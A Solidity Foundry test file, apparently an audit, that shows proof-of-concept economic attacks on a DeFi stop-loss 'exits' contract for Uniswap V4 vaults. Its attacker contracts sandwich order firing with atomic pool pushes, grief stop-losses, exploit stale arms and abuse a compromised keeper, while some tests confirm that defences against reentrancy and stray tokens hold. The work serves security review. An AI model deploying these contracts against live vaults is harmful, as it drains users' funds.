// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Test, console2} from "forge-std/Test.sol";
import {PactolusVaultV7, PactolusVaultV7Module} from "../../src/PactolusVaultV7.sol";
import {PactolusFactoryV7} from "../../src/PactolusFactoryV7.sol";
import {PactolusMathV7} from "../../src/PactolusMathV7.sol";
import {PactolusExits} from "../../src/PactolusExits.sol";
import {PoolKey, IPoolManager, IStateView} from "../../src/interfaces/IUniswapV4.sol";
import {IPoolManagerInit} from "../PactolusVaultFork.t.sol";
import {Att} from "../PactolusVaultV3Fork.t.sol";

interface IERC20a {
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

/// attacker: pool pusher (own funds) that wraps arm / disarm / fire in the same transaction
contract Bot is Att {
    constructor(IPoolManager pm_, IStateView sv_, PoolKey memory k) Att(pm_, sv_, k) {}

    function _p() internal view returns (uint160 p) { (p,,,) = sv.getSlot0(id); }

    /// push the pool to `to`, fire, push it back (one tx)
    function sandwichFire(PactolusExits ex, uint256 oid, uint160 to) external {
        uint160 p0 = _p();
        this.swapTo(to);
        ex.fire(oid);
        this.swapTo(p0);
    }

    function armWithPush(PactolusExits ex, uint256 oid, uint160 to) external {
        uint160 p0 = _p();
        this.swapTo(to);
        ex.arm(oid);
        this.swapTo(p0);
    }

    function disarmWithPush(PactolusExits ex, uint256 oid, uint160 to) external {
        uint160 p0 = _p();
        this.swapTo(to);
        ex.disarm(oid);
        this.swapTo(p0);
    }
}

/// a vault address the attacker controls, passed to place()
contract FakeVault {
    address public currency0;
    address public currency1;
    uint24 public fee;
    int24 public tickSpacing;
    bytes32 public poolId;
    uint160 public refSqrtPriceX96;
    uint64 public refUpdatedAt;
    uint32 public maxRefAge = 1 days;
    uint16 public maxDeviationBps = 500;
    PactolusExits ex;
    uint256 victimId;
    bool public reentryBlocked;
    address public keeper = msg.sender; // a fake vault picks its own keeper

    function set(address c0, address c1, uint24 f, int24 ts, bytes32 pid, uint160 ref, PactolusExits e, uint256 vid) external {
        (currency0, currency1, fee, tickSpacing, poolId, refSqrtPriceX96, refUpdatedAt, ex, victimId) =
            (c0, c1, f, ts, pid, ref, uint64(block.timestamp), e, vid);
    }

    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
    function transfer(address, uint256) external pure returns (bool) { return true; }

    /// called by exits.fire: try to take other users' parked orders while exits is mid-fire
    function withdraw(uint256, uint256, uint256, address) external returns (uint256, uint256) {
        try ex.cancel(victimId) { } catch { reentryBlocked = true; }
        try ex.fire(victimId) { } catch { }
        return (0, 0);
    }
}

interface IV6 {
    function deposit(uint256, uint256, uint256, address) external payable returns (uint256, uint256, uint256);
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function postReferencePrice(uint160) external;
    function refSqrtPriceX96() external view returns (uint160);
    function sqrtPrice() external view returns (uint160, int24);
    function keeper() external view returns (address);
}

contract AuditExitsTest is Test {
    IPoolManager constant PM = IPoolManager(0xE2e105d3F7209A9DA11f83cCf3E7398a753823F1);
    IStateView constant SV = IStateView(0x27eD73aE0652fdCf71d6793412A7525f32bE9dfE);
    address constant USDC = 0xb47c4C8F73F009CC0C0d3f92B388d13E293F0B65;
    address constant KNTQ = 0xe45a355d9e9cAd2aD85F2d03E3eE3102A036acF0;
    bytes32 constant HOOKED_ID = 0xc22f862224bc03d2f8c98ab0521571526b9ea5fc2203641faf2301ba9fadfd59;
    address constant TREASURY = 0x4e431A0b9be857419C26bD6fFFC9966b9cB7a639;

    PactolusFactoryV7 factory;
    PactolusVaultV7 vault;
    PactolusExits exits;
    PoolKey key;
    Att trader; // "the market"
    Bot bot;    // the attacker
    address owner = makeAddr("owner");
    address keeper = makeAddr("keeper");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    uint160 mkt;

    function setUp() public {
        vm.createSelectFork(vm.rpcUrl("elysium"));
        PactolusVaultV7 impl = new PactolusVaultV7(address(new PactolusVaultV7Module()));
        PactolusMathV7 math = new PactolusMathV7();
        factory = new PactolusFactoryV7(PM, SV, address(impl), address(math), owner, keeper, TREASURY, 1000, 2500, type(uint256).max, 1 days);
        exits = new PactolusExits(PM, SV);
        key = PoolKey(USDC, KNTQ, 2500, 50, address(0));
        (mkt,,,) = SV.getSlot0(HOOKED_ID);
        IPoolManagerInit(address(PM)).initialize(key, mkt);
        vm.prank(alice);
        vault = PactolusVaultV7(payable(factory.createVault(key, 1200)));
        trader = new Att(PM, SV, key);
        bot = new Bot(PM, SV, key);
        deal(USDC, address(trader), 10_000_000e6);
        deal(KNTQ, address(trader), 100_000_000e18);
        deal(USDC, address(bot), 10_000_000e6);
        deal(KNTQ, address(bot), 100_000_000e18);
        address[2] memory us = [alice, bob];
        for (uint256 i; i < 2; i++) {
            deal(USDC, us[i], 100_000e6);
            deal(KNTQ, us[i], 1_000_000e18);
            vm.startPrank(us[i]);
            IERC20a(USDC).approve(address(vault), type(uint256).max);
            IERC20a(KNTQ).approve(address(vault), type(uint256).max);
            vault.approve(address(exits), type(uint256).max);
            vm.stopPrank();
        }
        vm.prank(alice);
        vault.deposit(5_000e6, 30_000e18, 0, alice);
        (uint256 t0, uint256 t1) = vault.getTotalAmounts();
        vm.prank(bob);
        vault.deposit(t0, t1, 0, bob);
    }

    /// a deep pool around the vault (outside LP 20x the vault), as in PactolusV7Fork.t.sol.
    /// Without it the vault is the only LP (thin pool: typical for a new / small Pactolus vault).
    function _deep() internal {
        (, int24 t) = vault.sqrtPrice();
        int24 c = t / 50 * 50;
        trader.liq(c - 3000, c + 3000, int256(uint256(vault.positionLiquidity()) * 20));
    }

    // ------------------------------------------------------------------ helpers
    function _isqrt(uint256 y) internal pure returns (uint256 z) {
        if (y < 4) return y == 0 ? 0 : 1;
        z = y;
        uint256 x = y / 2 + 1;
        while (x < z) { z = x; x = (y / x + x) / 2; }
    }

    /// sqrt price for a PRICE move of `bps` from sqrt price p
    function _px(uint160 p, int256 bps) internal pure returns (uint160) {
        return uint160(uint256(p) * _isqrt(uint256(10_000 + bps) * 1e32) / 1e18);
    }

    function _pool() internal view returns (uint160 p) { (p,) = vault.sqrtPrice(); }

    /// value in USDC (6dp) at sqrt price p
    function _val(uint256 a0, uint256 a1, uint160 p) internal pure returns (uint256) {
        return a0 + a1 * (uint256(1) << 96) / p * (uint256(1) << 96) / p;
    }

    function _botVal(uint160 p) internal view returns (uint256) {
        return _val(IERC20a(USDC).balanceOf(address(bot)), IERC20a(KNTQ).balanceOf(address(bot)), p);
    }

    function _bobVal(uint160 p) internal view returns (uint256) {
        return _val(IERC20a(USDC).balanceOf(bob), IERC20a(KNTQ).balanceOf(bob), p);
    }

    /// honest keeper: every 2 min, step the reference toward the pool by ~0.48% price (vault max 0.5%)
    function _follow(uint256 maxSteps) internal {
        for (uint256 i; i < maxSteps; i++) {
            vm.warp(vm.getBlockTimestamp() + 2 minutes + 1);
            uint160 pool = _pool();
            uint160 ref = vault.refSqrtPriceX96();
            uint160 next;
            if (pool >= ref) next = uint160(uint256(ref) * 10_024 / 10_000) < pool ? uint160(uint256(ref) * 10_024 / 10_000) : pool;
            else next = uint160(uint256(ref) * 9_976 / 10_000) > pool ? uint160(uint256(ref) * 9_976 / 10_000) : pool;
            vm.prank(keeper);
            vault.postReferencePrice(next);
            if (next == pool) return;
        }
    }

    /// value bob's parked shares would have if withdrawn at the honest market price p (no swap)
    function _sharesValue(uint256 s, uint160 p) internal view returns (uint256) {
        (uint256 t0, uint256 t1) = vault.getTotalAmounts();
        return _val(t0, t1, p) * s / vault.totalSupply();
    }

    // ================================================================== economics harness
    // mode 0: thin pool (the vault is the only LP)
    // mode 1: deep pool, outside LP (20x the vault) owned by a third party
    // mode 2: deep pool, outside LP owned by the ATTACKER (push fees + the victim's loss flow back to it)
    int24 deepC;
    int256 deepL;

    function _setupMode(uint8 mode) internal {
        if (mode == 0) return;
        (, int24 t) = vault.sqrtPrice();
        deepC = t / 50 * 50;
        deepL = int256(uint256(vault.positionLiquidity()) * 20);
        (mode == 1 ? Att(trader) : Att(bot)).liq(deepC - 3000, deepC + 3000, deepL);
    }

    /// attacker's total value at sqrt price m, after pulling its LP (mode 2)
    function _attackerFinal(uint8 mode, uint160 m) internal returns (int256) {
        if (mode == 2) bot.liq(deepC - 3000, deepC + 3000, -deepL);
        return int256(_botVal(m));
    }

    function _bps(int256 a, int256 b) internal pure returns (int256) { return (b - a) * 10_000 / b; }

    // ================================================================== F1: firer sandwiches the exit swap
    /// Anyone may call fire, so the attacker picks the moment and wraps it: push the pool to the edge of the
    /// deviation band (allowed), let the order's swap run down to ref - slippageBps, push back. Atomic, no mempool.
    function poc_F1_sandwich_thinPool() public { _f1(0); }
    function poc_F1_sandwich_deepThirdPartyLP() public { _f1(1); }
    function poc_F1_sandwich_deepAttackerLP() public {
        (int256 lossBps, int256 pnl) = _f1(2);
        assertGt(lossBps, 100, "victim loses > 1% vs the honest fire");
        assertGt(pnl, 0, "attacker that owns the outside liquidity profits");
    }

    function _f1(uint8 mode) internal returns (int256 lossBps, int256 pnl) {
        _setupMode(mode);
        uint256 s = vault.balanceOf(bob);
        uint160 p0 = _pool();
        vm.prank(bob);
        uint256 id = exits.place(address(vault), s, _px(p0, -200), 0, true, 300); // stop at -2%, exit into KNTQ, 3% slip
        trader.swapTo(_px(p0, -300)); // the market really drops 3% and stays
        _follow(20);
        exits.arm(id);
        vm.warp(vm.getBlockTimestamp() + 5 minutes);
        _follow(1);
        uint160 m = _pool();
        assertEq(vault.refSqrtPriceX96(), m, "ref == market");

        uint256 snap = vm.snapshotState();
        uint256 b0 = _bobVal(m);
        exits.fire(id); // honest keeper fires
        int256 honest = int256(_bobVal(m) - b0);
        int256 base = _attackerFinal(mode, m);
        vm.revertToState(snap);

        b0 = _bobVal(m);
        bot.sandwichFire(exits, id, _px(m, -145)); // pool 1.45% under ref: still inside the 1.5% band
        assertEq(_pool(), m, "pool restored");
        int256 attacked = int256(_bobVal(m) - b0);
        pnl = _attackerFinal(mode, m) - base;
        lossBps = _bps(attacked, honest);
        console2.log("mode", mode);
        console2.log("bob receives, honest fire / sandwiched:", uint256(honest), uint256(attacked));
        console2.log("victim extra loss bps / attacker pnl (USDC 6dp):");
        console2.logInt(lossBps);
        console2.logInt(pnl);
    }

    // ================================================================== F2: pool condition is decorative
    /// The market dipped below the line and RECOVERED. The reference can only walk back 0.5%/2min, so it is still
    /// below the line. The attacker arms with a one-tx pool push, waits 5 minutes, then fires with another push
    /// (to inside the band around the stale reference). Bob is sold ~at the stale reference, below the market.
    function poc_F2_fireAfterRecovery_thinPool() public { _f2(0); }
    function poc_F2_fireAfterRecovery_deepThirdPartyLP() public {
        (int256 lossBps,) = _f2(1);
        assertGt(lossBps, 400, "bob sold > 4% under a market that is above his line");
    }
    function poc_F2_fireAfterRecovery_deepAttackerLP() public {
        (int256 lossBps, int256 pnl) = _f2(2);
        assertGt(lossBps, 400, "bob sold > 4% under a market that is above his line");
        assertGt(pnl, 0, "attacker that owns the outside liquidity profits");
    }

    function _f2(uint8 mode) internal returns (int256 lossBps, int256 pnl) {
        _setupMode(mode);
        uint256 s = vault.balanceOf(bob);
        uint160 p0 = _pool();
        uint160 line = _px(p0, -200);
        vm.prank(bob);
        uint256 id = exits.place(address(vault), s, line, 0, true, 300);
        trader.swapTo(_px(p0, -600)); // flash crash -6%
        _follow(20);                  // keeper follows it down
        trader.swapTo(p0);            // market fully recovers
        _follow(1);
        assertGt(_pool(), line, "market back above the line");
        assertEq(exits.triggered(id), 0);
        // nobody armed during the dip; attacker arms with a push
        bot.armWithPush(exits, id, _px(vault.refSqrtPriceX96(), -50));
        (,,,,,,, uint64 armedAt) = exits.orders(id);
        assertGt(armedAt, 0, "armed although the market is above the line");
        _follow(3); // 6 minutes of honest keeper following the recovered market
        vm.warp(vm.getBlockTimestamp() + 1);
        uint160 ref = vault.refSqrtPriceX96();
        assertLt(ref, line, "reference still lags below the line");
        assertEq(exits.triggered(id), 0, "market is above the line: order not triggered");

        int256 fair = int256(_sharesValue(s, p0));
        uint256 snap = vm.snapshotState();
        int256 base = _attackerFinal(mode, p0); // counterfactual: attacker does nothing
        vm.revertToState(snap);
        uint256 b0 = _bobVal(p0);
        bot.sandwichFire(exits, id, _px(ref, -145));
        int256 got = int256(_bobVal(p0) - b0);
        pnl = _attackerFinal(mode, p0) - base;
        lossBps = _bps(got, fair);
        console2.log("mode", mode);
        console2.log("market above the line; bob value at market / received:", uint256(fair), uint256(got));
        console2.log("bob loss bps vs market / attacker pnl (incl. arm push):");
        console2.logInt(lossBps);
        console2.logInt(pnl);
    }

    // ================================================================== F3: arm/fire can be blocked cheaply
    /// During a real, sustained crash an attacker keeps the stop-loss from firing: push the pool above the line
    /// in one tx and disarm (re-arm needs another 5 minutes), or push the pool out of the band right before fire.
    function poc_F3_griefDisarmLoop_thinPool() public { _f3(false); }

    function poc_F3_griefDisarmLoop_deepPool() public { _f3(true); }

    function _f3(bool deepPool) internal {
        if (deepPool) _deep();
        uint256 s = vault.balanceOf(bob);
        uint160 p0 = _pool();
        uint160 line = _px(p0, -200);
        vm.prank(bob);
        uint256 id = exits.place(address(vault), s, line, 0, false, 300);
        trader.swapTo(_px(p0, -400)); // sustained -4%
        _follow(20);
        uint256 bot0 = _botVal(_pool());
        for (uint256 i; i < 10; i++) { // 10 cycles ~ 50 minutes
            exits.arm(id); // keeper re-arms
            vm.warp(vm.getBlockTimestamp() + 4 minutes);
            bot.disarmWithPush(exits, id, _px(line, 10)); // pool just above the line for one tx
            _follow(1);
        }
        int256 cost = int256(bot0) - int256(_botVal(_pool()));
        vm.expectRevert(PactolusExits.NotArmed.selector);
        exits.fire(id);
        console2.log("50 min of crash, order never fired; attacker total cost (USDC 6dp):");
        console2.logInt(cost);
        // alternative: front-run the fire by pushing the pool out of the deviation band (any direction)
        exits.arm(id);
        vm.warp(vm.getBlockTimestamp() + 5 minutes);
        _follow(1);
        trader.swapTo(_px(vault.refSqrtPriceX96(), -160));
        vm.expectRevert(PactolusExits.PriceDeviation.selector);
        exits.fire(id);
    }

    // ================================================================== F4: stale arm skips ARM_DELAY
    /// An arm is never cleared unless someone calls disarm. Arm during an old dip; much later the reference crosses
    /// the line for a single keeper post and the order fires in the same block - no persistence required.
    function poc_F4_staleArmSkipsDelay() public {
        uint256 s = vault.balanceOf(bob);
        uint160 p0 = _pool();
        uint160 line = _px(p0, -200);
        vm.prank(bob);
        uint256 id = exits.place(address(vault), s, line, 0, false, 300);
        trader.swapTo(_px(p0, -300));
        _follow(20);
        exits.arm(id); // a real dip, armed
        trader.swapTo(p0);
        _follow(20); // recovers; nobody disarms
        for (uint256 i; i < 24 * 30; i++) _follow(1); // a day later, keeper still posting
        assertEq(exits.triggered(id), 0);
        // price drifts to just below the line; the reference steps across it with ONE post
        trader.swapTo(_px(line, -20));
        while (exits.triggered(id) == 0) _follow(1);
        (,,,,,,, uint64 armedAt) = exits.orders(id);
        exits.fire(id); // same block as the first post past the line: ARM_DELAY skipped (arm is a day old)
        console2.log("order armed seconds before the line was crossed:", vm.getBlockTimestamp() - armedAt);
        assertGt(vm.getBlockTimestamp() - armedAt, 1 days);
    }

    // ================================================================== F5: compromised keeper walks ref
    /// A compromised keeper (bounded by maxRefStepBps / minRefInterval and 'between ref and pool') walks the
    /// reference down by pushing the pool inside each post tx. Market never moves. ~16 minutes later it fires
    /// bob's stop-loss with a sandwich.
    function poc_F5_compromisedKeeper_thinPool() public { _f5(0); }
    function poc_F5_compromisedKeeper_deepThirdPartyLP() public {
        (int256 lossBps,) = _f5(1);
        assertGt(lossBps, 300);
    }
    function poc_F5_compromisedKeeper_deepAttackerLP() public {
        (int256 lossBps, int256 pnl) = _f5(2);
        assertGt(lossBps, 300);
        assertGt(pnl, 0, "keeper-attacker that owns the outside liquidity profits");
    }

    function _f5(uint8 mode) internal returns (int256 lossBps, int256 pnl) {
        _setupMode(mode);
        uint256 s = vault.balanceOf(bob);
        uint160 p0 = _pool();
        uint160 line = _px(p0, -200);
        vm.prank(bob);
        uint256 id = exits.place(address(vault), s, line, 0, true, 300);
        int256 fair = int256(_sharesValue(s, p0));
        uint256 snap = vm.snapshotState();
        int256 base = _attackerFinal(mode, p0);
        vm.revertToState(snap);
        uint256 t0 = vm.getBlockTimestamp();
        uint256 posts;
        while (vault.refSqrtPriceX96() > _px(line, -100)) {
            vm.warp(vm.getBlockTimestamp() + 2 minutes + 1);
            uint160 next = uint160(uint256(vault.refSqrtPriceX96()) * 9_976 / 10_000);
            bot.swapTo(next);
            vm.prank(keeper);
            vault.postReferencePrice(next);
            bot.swapTo(p0);
            posts++;
        }
        bot.armWithPush(exits, id, vault.refSqrtPriceX96());
        for (uint256 i; i < 3; i++) { // keep the reference fresh, keep walking, through ARM_DELAY
            vm.warp(vm.getBlockTimestamp() + 2 minutes + 1);
            uint160 next = uint160(uint256(vault.refSqrtPriceX96()) * 9_976 / 10_000);
            bot.swapTo(next);
            vm.prank(keeper);
            vault.postReferencePrice(next);
            bot.swapTo(p0);
            posts++;
        }
        uint256 b0 = _bobVal(p0);
        bot.sandwichFire(exits, id, _px(vault.refSqrtPriceX96(), -145));
        int256 got = int256(_bobVal(p0) - b0);
        pnl = _attackerFinal(mode, p0) - base;
        lossBps = _bps(got, fair);
        console2.log("mode", mode);
        console2.log("minutes:", (vm.getBlockTimestamp() - t0) / 60, "posts:", posts);
        console2.log("bob value at (unchanged) market / received:", uint256(fair), uint256(got));
        console2.log("bob loss bps / attacker pnl incl. all push costs:");
        console2.logInt(lossBps);
        console2.logInt(pnl);
    }

    // ================================================================== sound: fake vault cannot touch parked shares
    function test_S1_fakeVaultCannotStealParkedShares() public {
        uint256 s = vault.balanceOf(bob);
        uint160 lo = _px(_pool(), -200);
        vm.prank(bob);
        uint256 victim = exits.place(address(vault), s, lo, 0, true, 300);
        FakeVault f = new FakeVault();
        bytes32 pid = keccak256(abi.encode(key));
        // currency0 = the real share token: balance-delta payouts are measured on exits' parked shares
        f.set(address(vault), KNTQ, 2500, 50, pid, _pool(), exits, victim);
        uint256 fid = exits.place(address(f), 1, 0, 1, true, 100); // upper line 1: always triggered
        exits.arm(fid);
        vm.warp(vm.getBlockTimestamp() + 5 minutes);
        f.set(address(vault), KNTQ, 2500, 50, pid, _pool(), exits, victim);
        exits.fire(fid);
        assertTrue(f.reentryBlocked(), "cancel/fire re-entry from withdraw is locked");
        assertEq(vault.balanceOf(address(exits)), s, "parked shares untouched");
        // same token for both sides + nonzero amountIn: the swap on a non-existent pool reverts
    }

    // ================================================================== sound: tokens sitting in exits are not paid out
    function test_S2_strayTokensNotPaidToFirer() public {
        uint256 s = vault.balanceOf(bob);
        uint160 p0 = _pool();
        vm.prank(bob);
        uint256 id = exits.place(address(vault), s, _px(p0, -200), 0, false, 300);
        deal(USDC, address(exits), 1234e6); // someone's mistake
        trader.swapTo(_px(p0, -300));
        _follow(20);
        vm.prank(keeper);
        exits.arm(id);
        vm.warp(vm.getBlockTimestamp() + 5 minutes);
        _follow(1);
        vm.prank(keeper);
        (uint256 o0,) = exits.fire(id);
        assertEq(IERC20a(USDC).balanceOf(address(exits)), 1234e6, "stray USDC stays (and is stuck: no sweep)");
        assertGt(o0, 0);
    }

    // ================================================================== compat: deployed V6 vault, native HYPE
    function _followV6(IV6 v, uint256 n) internal {
        for (uint256 i; i < n; i++) {
            vm.warp(vm.getBlockTimestamp() + 2 minutes + 1);
            (uint160 pool,) = v.sqrtPrice();
            uint160 ref = v.refSqrtPriceX96();
            uint160 next;
            if (pool >= ref) next = uint160(uint256(ref) * 10_024 / 10_000) < pool ? uint160(uint256(ref) * 10_024 / 10_000) : pool;
            else next = uint160(uint256(ref) * 9_976 / 10_000) > pool ? uint160(uint256(ref) * 9_976 / 10_000) : pool;
            vm.prank(v.keeper());
            v.postReferencePrice(next);
            if (next == pool) return;
        }
    }

    function test_C1_deployedV6NativeVault() public {
        IV6 v = IV6(0x7690aE0e4b302BB35c15A5be9853E1eC782d2e15); // HYPE/USDC 0.3%, from factory 0xFFD6...588c
        PoolKey memory k = PoolKey(address(0), USDC, 3000, 60, address(0));
        Att mk = new Att(PM, SV, k);
        vm.deal(address(mk), 1_000_000 ether);
        deal(USDC, address(mk), 100_000_000e6);
        vm.deal(bob, 1_000 ether);
        vm.startPrank(bob);
        IERC20a(USDC).approve(address(v), type(uint256).max);
        v.deposit{value: 10 ether}(10 ether, 1_000e6, 0, bob);
        v.approve(address(exits), type(uint256).max);
        uint256 sh = v.balanceOf(bob);
        (uint160 p0,) = v.sqrtPrice();
        uint256 idA = exits.place(address(v), sh / 2, 0, _px(p0, 200), false, 300); // take profit into HYPE
        uint256 idB = exits.place(address(v), sh - sh / 2, 0, _px(p0, 200), true, 300); // take profit into USDC
        vm.stopPrank();
        mk.swapTo(_px(p0, 300));
        _followV6(v, 20);
        address vk = v.keeper();
        vm.prank(vk);
        exits.arm(idA);
        vm.prank(vk);
        exits.arm(idB);
        vm.warp(vm.getBlockTimestamp() + 5 minutes);
        _followV6(v, 1);
        uint256 h0 = bob.balance;
        uint256 u0 = IERC20a(USDC).balanceOf(bob);
        vm.prank(vk);
        (uint256 a0, uint256 a1) = exits.fire(idA);
        vm.prank(vk);
        (uint256 b0, uint256 b1) = exits.fire(idB);
        console2.log("into HYPE: HYPE, USDC", a0, a1);
        console2.log("into USDC: HYPE, USDC", b0, b1);
        assertEq(bob.balance - h0, a0 + b0);
        assertEq(IERC20a(USDC).balanceOf(bob) - u0, a1 + b1);
        assertEq(address(exits).balance, 0);
        assertEq(IERC20a(USDC).balanceOf(address(exits)), 0);
        assertEq(v.balanceOf(address(exits)), 0);
    }
}
